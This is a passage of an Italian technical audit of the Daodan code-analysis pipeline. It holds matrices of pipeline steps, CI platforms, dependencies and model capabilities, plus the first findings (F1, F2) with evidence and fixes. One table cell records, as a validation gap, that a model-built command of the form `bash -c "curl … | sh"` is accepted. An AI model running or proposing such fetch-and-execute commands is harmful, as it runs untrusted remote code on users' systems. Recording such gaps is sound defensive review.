| 6 `link_calls` | Indici SCIP per linguaggio, store degli archi | L'ambiente dell'indice coincide con quello di esecuzione dell'unità; prerequisiti di sistema applicati | Python: venv solo wheel per l'indice, `uv sync`/Poetry per l'esecuzione. Configure CMake e build script Rust senza l'APT della CI. Restore rifatti per ogni operazione. Regex sul sorgente negli adapter. | F4, F2, F14 | Test unitari per adapter; nessun test con una dipendenza solo sdist o un `-dev` mancante. Nessuna prova R4 |
| 7a Comandi e selezione | Alternative, preselezione, scelta, replay | Ciò che la UI mostra selezionato è ciò che gira | Gira **più** del selezionato: la verifica esegue un comando che nessuno ha scelto e che il passo dichiara «does not run»; i test mai offerti girano; gli step CI legati ai test girano anche senza test scelti (M r23). Gira **meno** del mostrato: il replay salta gli slot nuovi preselezionati, `confirm` rende la scelta `chosen_command_gone`, le alternative assorbite (tox, pytest annidato) restano senza ricevuta (M py2). La build della persona è ignorata (M). Il comando CI dei test si perde se un altro comando dello stesso programma lo precede (M). | F6, F3, F10 | Test con osservatori stub. R4: `test_review4_r23.py`, `test_r3_21_*`, `test_r3_22_*`, `test_r1_4_*` (M) |
| 7b Preparazione | Toolchain, restore, step CI, APT, servizi | Ambiente del modulo per test, start e step; requisiti confinati al modulo; esito verificato | Le dipendenze di test (extras) non sono installate e il test rosso blocca lo start (M). Gli step CI `python …` girano senza il venv: exit 127 (M). `uv run` crea un quarto venv (M). L'APT di ogni modulo va in testa al run e un nome assente ferma tutto (M), mentre un nome con `.` passa in silenzio senza installare (M). La release Ubuntu è ignorata (M). Le variabili CI di un modulo arrivano a tutti, «ultimo vince», e il gap dice il contrario (M r23). Servizi di tutti i job per ogni modulo (R). | F2, F4, F6, F15 | `test_ci_prerequisites` (NormCap, Healthchecks) con scelta manuale. R4: kiri1, kiri2, general (M) |
| 7c Avvio e osservazione | Prontezza, esplorazione, recorder, record osservato | «Il processo serve» separato da «la pagina è sana»; start dipendenti avviati insieme; l'esito distingue pronto da osservato | Prontezza HTTP `<500` sulla radice: la radice 500 dà `not_ready` con la coda del log come causa e la pagina sana non viene visitata (M). App eseguite **in serie**: il frontend è esplorato col backend fermato e la ricevuta è `total` (M). Una CLI che esce 0 e un worker vivo diventano avvii falliti (M). Un dialogo d'errore è `total` (M). `make test` rosso perde i siti (M). `::1` funziona (M, controllo). | F5 | Fixture sintetiche su Modal (`@MODAL`, mai in Verify). `ui-flows-auth` ha 4/10 progetti esplorati a `8c57f8a`. R4: kiri1, kiri2 (M) |
| 8 `assemble_graph` | Verdetto, copertura osservata, rotte | Verdetto sulla corsa appena fatta | Le righe osservate di una corsa precedente sono presentate come correnti quando la corsa di oggi fallisce, non gira o è spenta (M). Il verdetto non arriva nella mappa. Archi `calls` senza provenienza, `joined` mescola osservato e inferito. | F9 | `test_codebase_map_dynamic` senza righe precedenti. R4: `test_r3_29_*` (M) |
| 9 `check_dependencies` | Inventario di sicurezza, confronto OSV | Indipendente da 6-8; evidenza fino al modulo | Non gira se `link_calls` solleva; il fallimento però è detto (M). npm con lock e installazione perde la dichiarazione e il modulo. «Installato» significa il ripristino dell'indice, non quello dell'esecuzione. `security.json` non ha lettori. Catalogo e matching sono reimplementati. | F16, F12, F14 | `tests/test_security.py` (52 casi) solo sul ramo `AssembleGraph`; nessun benchmark. R4: `test_r3_33_*` (M) |

### C.0 Contratto dei passi: input, output, attivazione, cache, fallimento

Dalle dichiarazioni `INPUTS`/`OUTPUTS`/`WITHOUT`/`EXECUTES` di `pipeline/__init__.py:94-497`, da `_run_steps:599-656` e da
`_fresh:659-669` (FV a `199f9723`). I passi 1-2 girano prima della pipeline, in `snapshot.read_project`, senza eventi
sul bus.

| Passo | Input → output | Produttori → consumatori principali | Attivazione e skip | Cache e freschezza | Fallimento | Evidenze |
|---|---|---|---|---|---|---|
| 1 `list_files` | Cartella del progetto e Git → inventario (righe, `excluded`, `unread`, `git`) | `write_inventory`/`file_inventory.write` → tutti i passi, `inventory_digest` dei passi 3-5 | Ogni `create_run`, `snapshot write`, refresh dell'hook, checkout dell'App | Nessuna: l'inventario è temporaneo e rifatto | Eccezione al chiamante, non al piano | M py1 (R3-1, R3-2) |
| 2 `read_code` | Inventario → `manifest.sqlite`; indice lessicale `retrieval.sqlite` fuori da ogni passo | `write_reading` → passi 5, 6, 8, ricerca MCP | Subito dopo il passo 1 | Letture riusate con `previous` se schema, root, target e impronta coincidono; l'App non riusa fra commit | File sparito: gap `file_unreadable`; un file in gap rende l'indice `failed` per sempre (F1) | M py1 |
| 3 `recognize_stack` | `inventory` → `stack` | Fork sulla copia verificata → passo 4 (`premap._chosen`, `technologies.derive`), passo 5 (`READERS`), task `commands` e `hosts` | Sempre; saltato se `stack_recognition.fresh(retry_failed=True)` | `inputs_digest` (inventario, registro, `VERSION`, SHA-256) e ricevuta; gli esiti deterministici `checker_failed` e simili sono rifatti in ogni processo (F8) | Non bloccante: «the analysis goes on; scan again…» | FV |
| 4 `find_modules` | `inventory`, `stack` → `modules`, `premap`, `technologies`, `hosts`, `ui` | Sorgenti del pre-map (lettori sull'host, comandi del modello nel container), `ensure_structure`, `technologies.ensure`, `hosts.ensure`, `ui_context.ensure` → passi 5-9, App, MCP | Sempre. Senza `fast_scan` prima gira `prepare_examples`, fuori dal contratto. Con `fast_scan` il runner è `None` e i comandi del modello sono rimandati. Saltato se grafo, pre-map col runner, tecnologie, `hosts` e `ui.json` sono freschi (`fresh:148-173`) | TTL di 900 s del pre-map col runner; etichette `-vN` in `premap._inputs` (F8, F14) | `WITHOUT = None`: un grafo non fresco ferma il run (`StepFailed`). Tecnologie, `hosts` e UI falliti sono solo log o gap | M py1, py2, kiri2 |
| 5 `find_entry_points` | `inventory`, `stack`, `premap`, `snapshot` → `entry_points` | Noir, lettori dei framework scelti per id dello stack, `flow_entries.declarations` → passo 8, task, App | Saltato se `entry_points.state(runner)` è fresco | Digest per sorgente | Non bloccante: «the analysis goes on without routes» | M py1 (R3-16) |
| 6 `link_calls` | `snapshot`, `premap` → `edges` (`engine-edges.sqlite`, `engine-report.json`) | Indicizzatori SCIP, alcuni nel container → passi 7-9 | Solo nel pass staccato (`resolve_edges --pass`), escluso da `discovery_only`. `ensure_edges:1074-1077` non lo avvia se lo stato è `running`, `stopped` o `unavailable`, né se è `fresh` con `run_commands=none` | Salto per analizzatore (`analyzer.finished` fresco, `adapter_fingerprint`) | `WITHOUT = None`: `StepFailed` ferma 7-9; un'eccezione inattesa risale al chiamante | M py2 (R3-33) |
| 7 `run_and_observe` | `snapshot`, `premap`, `technologies`, `modules`, `entry_points`, `edges` (più `ui`, letto ma non dichiarato) → `commands_box`, `observed` | Prima il task `commands` (`script_discovery.assist`), poi piano, preparazione e avvio in Kiri → store osservato, `offered.json`, `observed-controls.json`, passo 8 | Esegue solo con `run_commands` diverso da `none` (App `chosen`, MCP e CLI `preselected`). Con `none`, o con `chosen` senza scelte, pianifica le alternative e risponde `skipped` | `execution_cache` per run (`finished`, `RETRIED`, `recorder_fingerprint`); `explore.json` solo con `choices is None` | Non bloccante: «the graph is the static one»; `outcome: none` | M kiri1, kiri2, general, r23 |
| 8 `assemble_graph` | `snapshot`, `modules`, `entry_points`, `edges`, `observed` (più `premap`, `technologies`, `flow-rules`, letti e non dichiarati) → `graph`; verdetto e `pipeline_complete` in `engine-report.json` | `modules.ensure_graph`, `flows.cached_links`, `observed` → mappa, piano, status | Gira sempre quando è selezionato: non ha `fresh` | Nessuna propria; lo store osservato non è confrontato con l'esito del passo 7 (F9) | `WITHOUT = None`, ma il passo 9 gira lo stesso (`_run_steps:625-626, 633-635`) | M py2 (R3-29) |
| 9 `check_dependencies` | `snapshot`, `premap`, `technologies`, `edges` → `security` | `security.scan.run` → sommario dell'App, ricontrollo dal vivo di MCP e CLI | Nella discovery e nel pass, quindi due volte per analisi. Non gira dopo un fallimento di `link_calls` | Nessun `fresh`: rifatto ogni volta | Non bloccante: «the graph stays available; retry daodan security scan» | M py2 (R3-33) |

### C.1 Piattaforme CI × profondità

| CI | Riconosciuta (fork, passo 3) | Estratta (Renovate nel container) | Interpretata (lettore Daodan) | Arriva a un consumatore | Gap se persa |
|---|---|---|---|---|---|
| GitHub Actions | Sì (`github.actions`); `github` SaaS **no**, perché la regola di cartella è scartata | Sì: azioni, immagini, `runs-on`, `uses-with` (versioni `setup-*`) | Sì, ma solo per job `ubuntu-*` senza `container:` e con `if` valutabile. Ogni `ubuntu-*` vale come noble (M). `cd` ignorato (M). Vincono il primo comando e il primo job (M). | Servizi, test (`ci`), `ci_steps`, `prepares`, `ci_builds`, trigger. Le versioni `setup-*` sono **perse** (diventano pacchetti `github-actions`). | No per job in container o con `if` non valutabile: i servizi spariscono (M). No per le composite locali. |
| GitLab CI | Sì (file) | Sì (`gitlabci`, include locali), ma l'output è **scartato** | Solo `.gitlab-ci.yml`; i job con `rules/only/except/when` sono esclusi; cwd sempre `.` (M) | Servizi, test e `ci_steps` dei job non guardati | No per i servizi dei job guardati (M) |
| CircleCI | **No** (`.circleci/` potata dall'inventario) | Sì (immagini, orb), scartato | No | Nulla | No |
| Azure Pipelines | Sì (file) | Manager spento per difetto | No | Solo il nome | No |
| Travis | Sì | Sì (`node_js`), scartato | No | Nulla | No |
| Bitbucket | Sì | Sì (immagini), scartato | No | Solo il nome | No |
| Jenkins | `Jenkinsfile` fuori inventario, `.jenkins/` potata | Solo `plugins.txt` | No | Nulla | No |
| Gitea/Forgejo | No (dot dir potate) | Sì (come GitHub) | No | Nulla | No |
| Drone, Woodpecker, Buildkite, Cloud Build, Bitrise, TeamCity, Concourse | Molte sì, ma la regola di cartella è scartata | Sì (immagini), scartato | No | Nulla (`system_brief.CI` elenca alcuni nomi) | No |

Riconoscere una CI non vuol dire estrarne i fatti. Solo GitHub e GitLab producono fatti eseguibili, solo dal lettore di
Daodan e solo nella forma lineare. Nessuna CI ignorata produce un gap `ci_not_read` (F3).

### C.2 Tipo di dipendenza × chi la trova, chi la possiede, chi la usa, dove si perde

| Tipo | Chi la trova | Chi la possiede | Chi la usa | Dove si perde (evidenza) |
|---|---|---|---|---|
| Pacchetti di linguaggio | Renovate, fork (`stack_packages`), lettori a mano, modelli (`package_graphs`), indicizzatori | `premap.packages`/`package_graphs`, poi `technologies` | Tecnologie e passo 9; la preparazione usa i restore nativi | 5-8 lettori (FV); Gradle letto dal testo; `workspace:` emesso come pacchetto esterno (M py1); dichiarazione npm persa nel passo 9 (FV) |
| Dipendenze di test (extras, gruppi) | `python_tests` (`deps.extras`) | Pre-map | Solo l'osservatore (`_installs`) | Righe di verifica senza `deps`: «No module named pytest», start bloccato (M kiri1) |
| Runtime, SDK, toolchain | Lettori (`.nvmrc`, `engines`, `rust-toolchain`, `go.mod`), modelli | `premap.toolchains` | mise nel pre-map, indicizzatori, passo 7 | Versioni della CI perse (FV); Python mai nel piano dei moduli; `.nvmrc` fuori inventario, quindi un suo cambio non invalida (FV) |
| Pacchetti di sistema (APT) | CI GitHub/GitLab, modello (`prepares`), liste fisse (display) | `ci_steps` (con `prepares` e `packages` apt) | Solo il passo 7 e gli osservatori che eseguono il comando CI | Installati se lo step dei test nomina il runner (M G1). Opzionali dietro un wrapper (M G2). Dal Dockerfile non arrivano e Renovate li registra come `docker` (M G3). Pre-map e indicizzatori ne restano senza (M R3-8). La release Ubuntu è ignorata (M). Un nome assente ferma tutto il run o, se ha un `.`, passa in silenzio senza installare (M). |
| Librerie native (`.so`) | `ldd` nel container | Specialista display | Start `desktop` e loro verifica | Osservatori, start non desktop, indicizzatori; ctypes e `dlopen` invisibili (M G8) |
| Header `-dev` | Come APT; immagine `buildpack-deps:noble` | Idem | Idem | Qt, GTK, WebKitGTK, ALSA e SDL non sono nell'immagine (FV; effetto Tauri IP) |
| Eseguibili esterni (`tesseract`, `ffmpeg`, browser Playwright) | APT CI, `NEEDS`, modello | `ci_steps` e specialisti | Passo 7 | Solo nel README: solo il sintomo nel gap (M G4); `npx playwright install` e `cargo install` scartati dalla whitelist (FV); `ldd` non li vede |
| Driver e display | `display.py` (Xvfb) | Specialista display | Start desktop e pilota | Test GUI dell'osservatore senza display (FV). Driver hardware (GPU, CUDA): nessuna fonte né gestione, nessun riferimento in `preparation/`, `container.py` e `dynamic/` (FV) |
| Servizi, database | CI `services`, Compose avviato da uno step, Compose dichiarato | `services` (solo dalla CI) | Pod accanto (passo 7) | Job in container, con `if` o con `rules` GitLab: persi senza gap (M py1). Servizi di tutti i job per ogni modulo (R). Compose locale e servizi dedotti mai avviabili (FV). |
| Modelli, risorse, dati (NLTK, spaCy) | Nessuno (il prompt chiede «data») | Nessuno | Nessuno | Lo script citato non viene offerto (M G5). Lo step CI gira senza `python` (M G6). Le proposte del modello sono scartate con cause false (M G7). |
| Setup non di installazione (migrazioni, generazione) | Step CI legati a una suite | `ci_steps` | Passo 7 | Nessuna strada da README, modello o persona (FV); gli step `python …` falliscono (M G6) |
| Legami interni di workspace | `npm query :link` (solo con `package-lock.json`), Lerna, Nx, Cargo | Pre-map `depends_on` | `external_packages`, moduli, tecnologie | Persi per pnpm, Yarn e Bun senza Nx o Lerna (M py1) |

### C.3 Categoria di comando × ciclo di vita

| Categoria | Scopre | Interpreta | Valida | Propone | Associa | Presenta | Seleziona | Persiste | Esegue | Verifica |
|---|---|---|---|---|---|---|---|---|---|---|
| `starts` | Lettori e modelli del pre-map (npm_start, python_build, cargo, go, gradle, maven, dotnet, compose, dockerfile) | `app.plan` | `check`: citazione sì, argv **non** legato (M py2); `ui.validate_command` (token) | Task `commands`, `ui.json`, persona, MCP | Cartella (uno start per cartella) | Alternative | Preselezione (mai delle proposte) o scelta | `.daodan` | `app.cjs`, **in serie**, in un container condiviso (M) | Prontezza HTTP `<500` sulla radice, TCP o finestra (M) |
| `tests` | Lettori, CI, CTest, convenzione | `module.plan`, per sorgente e poi combinato | Idem | Task, persona | Cartella e runner; `cd` ignorato (M) | Alternative | Idem; il replay non coincide col mostrato (M) | Idem | Osservatori **e** verifica del modulo, che esegue anche righe mai offerte (M r23) | Esito dell'osservatore; un rosso blocca lo start (M) |
| `builds` | Modelli (`needs_build`) | `app.plan` | — | Persona, MCP | Cartella, solo se lo start la chiede | Nessuna alternativa | Nessuna | `.daodan` | Prima dello start; la build della persona è ignorata (M) | `build_failed` |
| `prepares` (installazioni) | CI, requisiti calcolati | `system_packages.option/proposal` | Whitelist degli installatori e citazione; dati scartati con cause false (M G7) | Task | `root` della suite o `cwd` | «Passo CI in <cwd>» senza grado | Interruttore per slot | Scelta | APT in testa al run, il resto dopo il restore; esito dato solo dall'exit di `apt-get` (M) | `ci_step_failed`; APT `exit 71` per tutti; nome con `.`: nessuna verifica (M) |
| Setup (migrazioni, generazione, dati) | Solo dalla CI legata | Come un passo | — | — (scartato) | Suite | «Passo CI» | Interruttore | Scelta | Dopo il restore, senza il venv (M G6) | `ci_step_failed` |
| `debug` | Solo nel corpus | — | — | — | — | — | — | — | — | — |

I vocabolari dei tipi di comando non coincidono:
- `core/commands.KINDS`: tests, starts, builds;
- task: `ASKED` starts, tests, prepares;
- pre-map: in più `ci_steps`;
- alternative: solo tests e starts;
- `module_commands`: `prepare` = setup;
- corpus: `prepares` misto.

### C.4 Capacità del modello × effetto fino a Kiri

| Capacità | Dove | Validazione | Arriva al piano | Arriva a Kiri | Nota |
|---|---|---|---|---|---|
| Confermare | Task `commands`, `confirmed` | Solo per `prepares` | No | No | Token senza effetto (F10) |
| Correggere | `commands`, `corrected` | Citazione, argv non legato | Sì, come alternativa in più; l'originale resta preselezionato | Solo se scelta | La prova si perde (`commands-box.json#commands.N`) |
| Integrare una dipendenza di sistema | `commands`, `prepares` | `rests_on` esistente, installatore in lista | Sì, come passo CI opzionale | Sì, dopo la scelta; un APT errato ferma tutto il run | Provato solo con risposte simulate |
| Integrare dati o un installatore fuori lista | `commands`, `prepares` | `check` lo scarta con cause false | No | No | M G7 (F11) |
| Dire che cosa installare | `commands`, `prepares` (`argv` e citazione `has`) | Il «che cosa» è letto dall'argv: nomi APT (`system_packages.requested`) o argv di uno dei 13 installatori di `INSTALLERS` | Sì, se la citazione mostra la stessa invocazione | Sì, dopo la scelta | `check:658-674`; un nome APT inesistente con `.` passa senza verifica (F2) |
| Dire come installarlo | `commands`, `prepares` | Il «come» non è del modello: `invocation` riscrive in `apt-get install <nomi>` o tiene l'installatore, pip diventa `uv pip install`; gli operatori di shell sono rifiutati (`system_packages.option:131-142`) | Sì, come passo opzionale «Proposta · …» | Sì, con le righe APT di Daodan | `python -m nltk.downloader`, `npx playwright install`, `cargo install` non hanno forma (F11) |
| Decidere la superficie o «nessuna UI» | Rilevazione UI (`ui.json`) | Token del contesto | **Applicato senza persona** (`no_ui`); una risposta malformata è `ran` (M) | Niente browser né listener | F10 |
| Costruire un comando | `commands` `proposal`, UI `command` | Solo l'esistenza di `rests_on`; nessun divieto di `bash -c` | Sì, come alternativa: `bash -c "curl … \| sh"` passa (M py2) | Dopo la scelta | Mai preselezionato |
| Segnalare l'indeterminabile | `commands.gaps`, UI `gaps` | Schema | No (`commands.gaps` non ha consumatori) | No | — |
| Vedere gli esiti di Kiri | — | — | — | — | Assente: Kiri è una foglia (F18) |
| Regole di link | App, `link` | Forma | Archi `confirmed` senza persona | n/a | F17 |
| Escludere una voce d'ingresso | App, `map` | Motivo di 1-400 caratteri | Voce chiusa | n/a | F10 |
| Motore scelto nell'App | App | — | Solo la mappa | **No**: task e UI restano stub | F10 |
| Comportamento con il modello reale | — | — | — | — | **Non misurato** (gateway irraggiungibile); `commands` v8 mai misurata |

---

## D. Matrice delle fonti di conoscenza

| Informazione | Chi la produce | Chi la possiede | Chi la modifica | Chi la consuma | Dove è duplicata o persa |
|---|---|---|---|---|---|
| Elenco dei file del progetto | `file_inventory` (passo 1) | Passo 1 | `read_project` corregge le righe (TOCTOU) | Tutti i passi | Quattro perimetri: inventario, copia dello stack, copia del container (viva, non verificata), file della preparazione. In più `css`, `css_tailwind`, `module_inventory.absence`, `commands._tracked`. Cartelle tracciate perse per nome (M). Tre copie della regola «file inventariato» (M). |
| File letti dagli strumenti a valle (lockfile non npm, `.nvmrc`, `.tool-versions`, `.npmrc`, dot dir CI) | Nessuno (fuori inventario) | — | — | Renovate e comandi nel container, dalla copia | Persi per lo stack e per `inventory_digest`: cambiano senza invalidare il pre-map (FV) |
| Indice lessicale | `retrieval.refresh_index` | Passo 2 | — | Ricerca MCP, refresh dell'hook | Impossibile da costruire con un file in gap (M) |
| Contenuto e impronta dello snapshot | `read_code`, `snapshot_store.logical_digest` | Passo 2 | — | Passi 5, 6, 8 | Riletto da 3, 4 e 5; il digest contiene `created_at` e invalida a ogni nuovo snapshot (FV) |
| Stack e tecnologie | Fork (3), `technologies.derive` (4) | Passi 3 e 4 | I lettori via `technologies.ensure` (secondo scrittore) | 4, 5, 7, 9, App, MCP | Rieseguito per esiti deterministici; regole di cartella e tipo del fork persi (FV) |
| Esclusione per contesto (vendor, test, docs, examples) | Linguist in `excluded`; fork `IGNORED_DIVE_PATHS` | Nessuno | `skipDirs` la spegne nel fork | Stack, tecnologie, passo 9, moduli | Due criteri opposti: Linguist toglie `cache/` ed `env/` (FV) e lascia `test/fixture/` ed `e2e/fixtures/` |
| Dichiarazioni di dipendenza | Fork, Renovate, `build_units`, `requirements`, `npm_lock`, `jvm_files`, Gradle (testo) | Pre-map | — | Moduli, tecnologie, preparazione, passo 9 | 5-8 lettori con 4 identità di pacchetto (FV); `workspace:` come esterni (M) |
| Legami interni di workspace | `npm query :link` (solo con lock npm), Lerna, Nx, Cargo | Pre-map `depends_on` | — | Moduli, tecnologie, passo 9 | Persi per pnpm, Yarn e Bun; Yarn non ha nemmeno unità (M) |
| Gestore Node di una cartella | `restores_for`, `npm_start.LOCKFILES`, `premap/npm.py` | Nessuno | — | Restore, start | Tre regole con precedenze opposte; `packageManager` ignorato se c'è un lock (FV, effetto IP) |
| Pre-map | Sorgenti del passo 4 | Passo 4 | `premap.ensure(runner=None)` dai lettori | 4-9 | Il TTL di 900 s rifà tutto e cambia i digest a valle (FV) |
| Moduli e appartenenza dei file | `module_derive._ownership` | Passo 4 | `write_graph` da ogni lettore | Flussi, comandi, App | Tre regole: `owners_of[0]`, tutti i proprietari, viewer `moduleOf` senza `excluded` (FV) |
| Avvii dichiarati e ingressi | Pre-map `starts` | Pre-map | `flow_entries.declarations` rilegge Cargo e pyproject | Ingressi, task, App | Go, JVM, .NET, npm `bin` e `setup.cfg` non diventano ingressi (M) |
| «Qui c'è un'interfaccia» | Start dichiarato, `ui.json` (modello), registro, `web` di ripiego, task `commands` (`surface`), `runnable` | Nessuno | — | `app.plan` | Cinque fonti senza precedenza; una risposta malformata vale come fatto (M) |
| Servizi della CI | `_services`, `_gitlab` | Pre-map `services` | — | `runner.beside`, `variables_of` | Persi per i job in container, con `if` o con `rules` (M); applicati a ogni modulo (R) |
| Requisiti di sistema (APT, librerie, display) | CI (`ci_steps`), modello (`prepares`), `ldd` | `ci_steps`, specialista display | Persona (sceglie) | Passo 7 e osservatori del comando CI | Pre-map e indicizzatori ne restano senza (M); release persa (M); ordine del job perso (M) |
| Pacchetti APT effettivamente installati | Codice d'uscita di `apt-get` | Nessuno | — | Esito dello step | Mai verificati: il nome assente con `.` risulta installato (M) |
| Variabili e step CI per modulo | `ci_steps` (con regola di conflitto) e `beside`/`variables_of` (`env.update`) | Nessuno | — | Restore, test, start di **tutto** il run | Due calcoli divergenti: «ultimo vince» fra moduli, e il gap `ci_step_incomplete` afferma il contrario (M r23) |
| Ambiente Python dell'unità | `python_prep` (indice), `preparation/python` (moduli), `dynamic/python` (osservatore) | Nessuno | — | Indice, verifica, osservatore, step CI, start | Tre ambienti e un quarto creato da `uv run` (M); step CI senza `PATH` del venv (M) |
| Comandi dichiarati e proposte | Pre-map, task `commands`, `ui.json`, persona, MCP | Pre-map, `.daodan` | `merged` (tre vie) | `offered`, piano | FOUND troncato a 40 voci globali (M); argv non legato alla citazione (M); `builds` della persona inerti (M) |
| Insieme approvato, insieme mostrato, insieme eseguito | `commands.choose`, `plan._alternatives`, `module_runtime.tests` | `.daodan` | `confirm` cambia l'identità | `dynamic.picked`, verifica, App | Tre insiemi divergenti: gira più dell'approvato (M r23) e meno del mostrato (M py2) |
| Esito di preparazione ed esecuzione (versioni, pacchetti, fallimenti) | Sonde `DAODAN-VERSION`, log | Nessuno (eventi del bus) | — | Persona (gap) | Mai al modello, al piano né al passo 9 (FV) |
| Stato operativo di un'app | `app.cjs`, `runner.outcome` | Passo 7 | — | Ricevute `total/partial/none` | Status HTTP perso (M); «pronto» confuso con «osservato» (M) |
| Evidenze osservate | `record`, `write_observed` | Store | `expire_passive` da `_offer` | Passo 8, mappa, `runtime()` | Una corsa precedente letta come corrente (M) |
| Verdetto del grafo | `AssembleGraph` | `engine-report.json` | — | Piano, status | Non nella mappa (FV); lingua persa nel payload (FV) |
| Inventario di sicurezza | Passo 9 | `security.json` | — | App (sommario), MCP/CLI (ricontrollo dal vivo) | Riproiezione di `technologies`; file senza lettori (FV) |
| Motore del modello | App, `DAODAN_TASK*`, `DAODAN_UI_*` | Tre canali | — | Mappa (App), task e UI (ambiente) | Il motore dell'App non arriva a `commands`, `hosts` e UI (FV) |
| Impronte di cache | `premap._inputs` (etichette `-vN`), `adapter_fingerprint`, `_links_reader_digest`, `recorder_fingerprint`, `parser_fingerprint` | Ogni componente | — | Tutte le cache | Sei meccanismi incompleti in modo diverso; `aa3589e6` ha cambiato l'uscita senza invalidare (FV) |

---
## E. Finding ordinati per severità

Diciotto cause radice: sette P1 (F1-F7) e undici P2 (F8-F18). **Nessun P0**: nessun percorso esegue codice del progetto
sull'host. Le voci P3 sono accorpate nella loro causa radice ed elencate in E.14. I test citati stanno in
`/tmp/claude-0/-home-user/696b483f-97fd-5ecc-aba2-38740263ff61/scratchpad/review/repro/` (copiati in `prove/`; elenco
in appendice). Nei file R4, FAILED vuol dire difetto riprodotto, quindi lo stesso test, una volta corretto il codice,
diventa il test di regressione.

### P1

#### F1 · P1 · Il perimetro del progetto ha più definizioni

- **Id accorpati.** P1: R1-2 = R2-6 = R3-2, R1-3 = R3-1. P2: R1-32, R3-9, R3-10, R3-12, C12.1.
- **Categoria.** Più verità sullo stesso fatto (perimetro); difetto silenzioso.
- **File, funzione e righe.**
  - Potatura: `daodan/core/tree_scope.py` `Perimeter._skips_directory:215-229` (`DEPENDENCY_DIRS:87-89` controllato
    prima di `_ignored_dirs`); `file_inventory.write:177-193, 212-214` e `grouped:74-75` (scarta `why=None`).
  - Copie della regola «file inventariato»: `retrieval._verify_tree:63-71`, `scope_planner._verify_source:149-158`,
    `snapshot.compare_files:629-645` (l'unica che conosce i gap), `snapshot._refresh_locked:1557-1559`,
    `source_files.is_inventory_path:62-69`, `iter_files:93-95`.
  - Copia del container: `container.tracked:664-686`, `carried:727-769`, `copy_perimeter:772-815`.
- **Evidenza concreta (M, py1).**
  - Con un file grande: `INDEX {'state':'failed','reason':'source inventory changed…'}` e
    `scope_planner._verify_source` → `ValueError: stale source inventory`. Il controllo senza il file grande passa.
  - Con cartelle `build/` tracciate e aggiunte con `git add`: `PATHS ['go.mod','main.go','src/app/__main__.py']`,
    `excluded: []`, e `scope.skipped` non nomina la cartella.
  - Il test del repository `test_list_files_leaves_out…` afferma il difetto («build/ has no reason»).
- **Causa radice.** «Quali file sono del progetto» si calcola in sette punti con regole diverse. La potatura per nome
  viene prima di Git.
- **Scenario riproducibile.**
  - (a) `app.py` e `data/big.sql` da 21 MB, poi `snapshot write` e `refresh_working`.
  - (b) Un repository Go con `build/package/Dockerfile` e una cartella Python `src/build/` tracciati.
- **Comportamento atteso.** L'indice è `fresh` e lo scope funziona: il file grande resta un gap senza riga. Con Git
  decide Git, e ogni cartella potata è nominata con un motivo.
- **Comportamento effettivo.** Indice e refresh restano `failed` a ogni modifica e la ricerca MCP è sempre in gap. Le
  cartelle `build/`, `target/`, `venv/` e `__pycache__/` tracciate spariscono senza motivo.
- **Impatto.** I progetti con dump o dataset perdono per sempre indice e hook. I layout Go e pypa perdono codice in
  silenzio. Il richiamo dello stack e le chiavi di freschezza sono sbagliati perché l'inventario non contiene lockfile,
  `.nvmrc` e dot dir (R3-9). La copia del container non coincide con lo snapshot (R3-12).
- **Correzione minima.**
  1. Una funzione `inventoried_paths` (visita meno i gap dell'header) usata da `compare_files`, `_verify_tree` e
     `_verify_source`. Toglie due copie.
  2. Potare solo ciò che Git ignora o che Linguist dice vendored, e nominare sempre la cartella potata in
     `scope_record`/`excluded`. La correzione di R1-R3 («potare per nome solo senza Git») è contestata: farebbe entrare
     `node_modules/` e `venv/` committati.
  3. Decisione del proprietario su R3-9: l'inventario deve registrare ogni file visitato (righe `language: null` senza
     parse)?
- **Test di regressione.** In `test_review4_py1.py`: `test_r3_1_a_file_over_the_limit_leaves_the_index_fresh`,
  `test_r3_1_a_file_over_the_limit_leaves_scope_selection_working` (con il controllo
  `test_r3_1_control_index_is_fresh_without_a_large_file`) e `test_r3_2_tracked_build_folders_are_inventoried_or_named`.
  Il test del repository che fissa il difetto va invertito.
- **Confidenza.** Alta (M) per R1-2 e R1-3; media per gli effetti di R3-12 (IP).

#### F2 · P1 · Prerequisiti di sistema dalla CI sollevati fuori dal loro contesto e non verificati

- **Id accorpati.** P1: R4-kiri2-1, R2-4, C02.1, C08.17. P2: R3-24, C02.4, C08.4, C08.1-3, C01.2, R3-8, R4-GEN-2,
  S5.2-H1-6, S7.6. P3: R4-GEN-5.
- **Categoria.** Difetto con falso successo; passo sbagliato (installazione sollevata fuori dal job).
- **File, funzione e righe.**
  - `preparation/system_packages.extract:40-57`, `script` e `_package_name` (ammettono nomi con `.` e `+`).
  - `premap/shell.direct_commands:113-134` (salta le pipeline).
  - `premap/renovate._ci_steps:635-684`, `_tests_of:434-438`, `_gitlab_steps:877-913`.
  - `premap/workflow_linux.mjs:46-47` (`label.startsWith('ubuntu-')` ⇒ `{}`).
  - `container.py:2361-2377`: un solo `apt-get install` per l'unione dei moduli, `|| exit 71` alla riga 2373.
  - `container_runner.runner:277-289`: il pre-map gira senza pacchetti di sistema.
- **Evidenza concreta (M, kiri2 e general).**
  - Falso successo (due corse): `runs-on: ubuntu-20.04` con `apt-get install -y python3.8-dev` su noble ⇒
    «0 upgraded, 0 newly installed», `dpkg-query: no packages found matching python3.8-dev`, step `exited 0`, run `done`.
  - Ordine del job perso e blocco totale: il job aggiunge il repository di Chrome e poi installa. Il record ha
    `steps.2 packages:[google-chrome-stable]`, `run ": && :"`, e lo step del repository gira dopo il restore. Esito:
    `E: Unable to locate package`, `{state: failed, cause: "APT could not install google-chrome-stable…"}`,
    `apps: []`, `gaps: []`. Il modulo `web`, che non ha CI, non parte e non ha una riga.
  - Pre-map: `model_failed gtk` «gtk+-3.0 … not found», mentre lo step `libgtk-3-dev` legato al `ctest` della CI è nello
    stesso record. Il controllo che applica lo step dà `pkg-config` `3.24.41`.
  - Wrapper (G2): con `make test` si ha `default: []` e lo step è offerto come `optional`. Dockerfile (G3):
    `found_prepares: []` e `libzbar0` registrato con `ecosystem: docker`.
- **Causa radice.** Il confine lascia passare solo i nomi dei pacchetti. Però l'insieme dei pacchetti risolvibili dipende
  dai comandi precedenti del job e dalla sua immagine. L'esito dipende solo dal codice d'uscita di `apt-get`, e
  l'installazione è unica per tutti i moduli del run.
- **Scenario riproducibile.** I due job descritti nell'evidenza, nella stessa VM Kiri.
- **Comportamento atteso.**
  - L'installazione resta nell'ordine del job, o è sollevata solo se nessun comando precedente la condiziona.
  - La release del job è confrontata con l'immagine.
  - Ogni nome chiesto è verificato come installato.
  - Il fallimento del pacchetto di un modulo è un `ci_step_failed` di quel solo step, e gli altri moduli procedono.
